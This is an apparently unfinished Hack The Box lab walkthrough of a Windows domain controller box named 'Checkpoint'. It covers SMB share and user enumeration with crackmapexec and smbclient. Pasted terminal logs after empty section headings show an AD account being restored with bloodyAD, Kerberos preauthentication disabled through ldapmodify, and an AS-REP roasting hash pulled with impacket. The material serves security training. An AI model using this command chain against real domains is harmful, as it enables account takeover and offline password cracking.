# Checkpoint

<img width="100" height="443" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Walkthroughs/Boxes/Checkpoint/Images/chlogo.png" />

## Windows - Medium

- [**User Flag**](https://github.com/kittykrat/HacktheBox/blob/main/Walkthroughs/Boxes/Checkpoint/checkpoint.md#user-flag)
- [**Root Flag**](https://github.com/kittykrat/HacktheBox/blob/main/Walkthroughs/Boxes/Checkpoint/checkpoint.md#root-flag)
- [**Key Takeaways & Lessons Learned**](https://github.com/kittykrat/HacktheBox/blob/main/Walkthroughs/Boxes/Checkpoint/checkpoint.md#key-takeaways--lessons-learned)

### Machine Information:

As is common in real life pentests, you will start the Checkpoint box with credentials for the following account alex.turner / Checkpoint2024!

## User Flag

### TCP Port Scan:

First, we run a `crackmapexec` scan to validate our credentials and scan the directory.

`sudo crackmapexec smb 10.129.XXX.XXX -u 'alex.turner' -p 'Checkpoint2024!'`

The results from the scan:

```
SMB         10.129.13.201   445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:checkpoint.htb) (signing:True) (SMBv1:False)
SMB         10.129.13.201   445    DC01             [+] checkpoint.htb\alex.turner:Checkpoint2024! 
```

- Credentials provided are valid. The target is a Domain Controller named DC01 running Windows Server 2025.

***

- We then enumerated accessible SMB shares using CrackMapExec:

```
crackmapexec smb 10.129.13.201 -u 'alex.turner' -p 'Checkpoint2024!' --shares
```

```
SMB         10.129.13.201   445    DC01             [+] Enumerated shares
SMB         10.129.13.201   445    DC01             Share           Permissions     Remark
SMB         10.129.13.201   445    DC01             -----           -----------     ------
SMB         10.129.13.201   445    DC01             ADMIN$                          Remote Admin
SMB         10.129.13.201   445    DC01             C$                              Default share
SMB         10.129.13.201   445    DC01             DevDrop         READ            VS Code extensions share for approved .vsix packages compatible with VS Code engine 1.118.0
SMB         10.129.13.201   445    DC01             IPC$            READ            Remote IPC
SMB         10.129.13.201   445    DC01             NETLOGON        READ            Logon server share
SMB         10.129.13.201   445    DC01             SYSVOL          READ            Logon server share
```

- We see that the `DevDrop` share is particularly interesting. The description indicates it's used for VS Code Extensions (`.vsix` packages) compatible with engine version **1.118.0**. We have READ access.

***

- We connected to the DevDrop share to examine its contents:

```
smbclient //10.129.13.201/DevDrop -U 'checkpoint.htb/alex.turner%Checkpoint2024!' -c 'ls'
```

```
  .                                   D        0  Tue May 26 21:45:01 2026
  ..                                  D        0  Sat May  9 14:42:27 2026

                10459391 blocks of size 4096. 2464217 blocks available
```

- The DevDrop share is **completely empty.** No existing `.vsix` files to analyze.

***

- We checked if `alex.turner` has WinRM access for potential remote shell access:

```
crackmapexec winrm 10.129.13.201 -u 'alex.turner' -p 'Checkpoint2024!'
```

**Results:**

```
SMB         10.129.13.201   5985   DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:checkpoint.htb)
HTTP        10.129.13.201   5985   DC01             [*] http://10.129.13.201:5985/wsman
WINRM       10.129.13.201   5985   DC01             [-] checkpoint.htb\alex.turner:Checkpoint2024!
```

- WinRM is open (port 5985) but `alex.turner` does NOT have access. This user is not in the Remote Management Users group.

***

- We then enumerated all domain users accessible with our credentials:

```
crackmapexec smb 10.129.13.201 -u 'alex.turner' -p 'Checkpoint2024!' --users
```

**Results:**

```
SMB         10.129.13.201   445    DC01             [+] Enumerated domain user(s)
SMB         10.129.13.201   445    DC01             checkpoint.htb\Administrator                  Built-in account for administering the computer/domain
SMB         10.129.13.201   445    DC01             checkpoint.htb\Guest                          Built-in account for guest access to the computer/domain
SMB         10.129.13.201   445    DC01             checkpoint.htb\krbtgt                         Key Distribution Center Service Account
SMB         10.129.13.201   445    DC01             checkpoint.htb\alex.turner                    
SMB         10.129.13.201   445    DC01             checkpoint.htb\ryan.brooks                    
SMB         10.129.13.201   445    DC01             checkpoint.htb\svc_deploy                     Deployment service account
SMB         10.129.13.201   445    DC01             checkpoint.htb\james.harper                   
SMB         10.129.13.201   445    DC01             checkpoint.htb\sarah.mitchell                 
SMB         10.129.13.201   445    DC01             checkpoint.htb\emily.carter                   
SMB         10.129.13.201   445    DC01             checkpoint.htb\david.reynolds                 
SMB         10.129.13.201   445    DC01             checkpoint.htb\jessica.coleman                
SMB         10.129.13.201   445    DC01             checkpoint.htb\lauren.flores                  
SMB         10.129.13.201   445    DC01             checkpoint.htb\michael.torres                 
SMB         10.129.13.201   445    DC01             checkpoint.htb\kevin.patterson                
SMB         10.129.13.201   445    DC01             checkpoint.htb\brian.jenkins                  
SMB         10.129.13.201   445    DC01             checkpoint.htb\megan.perry                    
SMB         10.129.13.201   445    DC01             checkpoint.htb\max.palmer
```

- Identified 16 domain users. The account `svc_deploy` (Deployment service account) stands out as a potential target-service accounts are often over-privileged.

## Root Flag



## Key Takeaways & Lessons Learned







┌──(ldap_env)─(kali㉿kali)-[~/…/Walkthroughs/Boxes/Checkpoint/impacket/examples]
└─$ bloodyAD -u alex.turner -p 'Checkpoint2024!' \
  -d checkpoint.htb \
  --host DC01.checkpoint.htb \
  set restore 'S-1-5-21-3129162710-3498938529-1807524340-1102' \
  --newParent 'OU=Employees,DC=checkpoint,DC=htb'
[+] S-1-5-21-3129162710-3498938529-1807524340-1102 has been restored successfully under CN=Mark Davies,OU=Employees,DC=checkpoint,DC=htb


┌──(ldap_env)─(kali㉿kali)-[~/…/Walkthroughs/Boxes/Checkpoint/impacket/examples]
└─$ ldapmodify -H ldap://DC01.checkpoint.htb -Y GSSAPI -v << 'EOF'
dn: CN=Mark Davies,OU=Employees,DC=checkpoint,DC=htb
changetype: modify
replace: userAccountControl
userAccountControl: 4260352
EOF
ldap_initialize( ldap://DC01.checkpoint.htb:389/??base )
SASL/GSSAPI authentication started
SASL username: alex.turner@CHECKPOINT.HTB
SASL SSF: 256
SASL data security layer installed.
replace userAccountControl:
        4260352
modifying entry "CN=Mark Davies,OU=Employees,DC=checkpoint,DC=htb"
modify complete


┌──(ldap_env)─(kali㉿kali)-[~/…/Walkthroughs/Boxes/Checkpoint/impacket/examples]
└─$ python3 GetNPUsers.py \
  checkpoint.htb/alex.turner:Checkpoint2024! \
  -dc-ip DC01.checkpoint.htb \
  -request \
  -format hashcat
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

Name         MemberOf  PasswordLastSet             LastLogon  UAC      
-----------  --------  --------------------------  ---------  --------
mark.davies            2026-05-09 05:00:48.810501  <never>    0x410200 



$krb5asrep$18$mark.davies$CHECKPOINT.HTB$d159da06ac682e09d578dda1$fd0fc55ad59c3d75ff62f2f0ba023cc358ed4e1b10fc52510dda29121d1c8412212186049202adde0cae0a06bb1c753d5f6ab683fc58fe46ab625346d7a1784ed020c9d4b30ac136405d3a30f7bf39638fc67b0ef2edd9cac33b42c2751fb3bbee0d941369f666ca65da9310bcbf59dfbb51b37908b12f473f7feeb1b9148a35c6be46bc1a74793d2fee0b6703217c4dd8d3138743485bd037a015aac9ce9213d30541124225ebfce7611b391b83476d7505414fc97a2d1a03b8ab14ecd1af5c2ff570c7e25928a9c1c4f94104cb597d80adfc4e6d4b7281fc94e4bc786ba828b8cf94c9e3361f18c7d6d0626ed43a6885859e3e9116e740
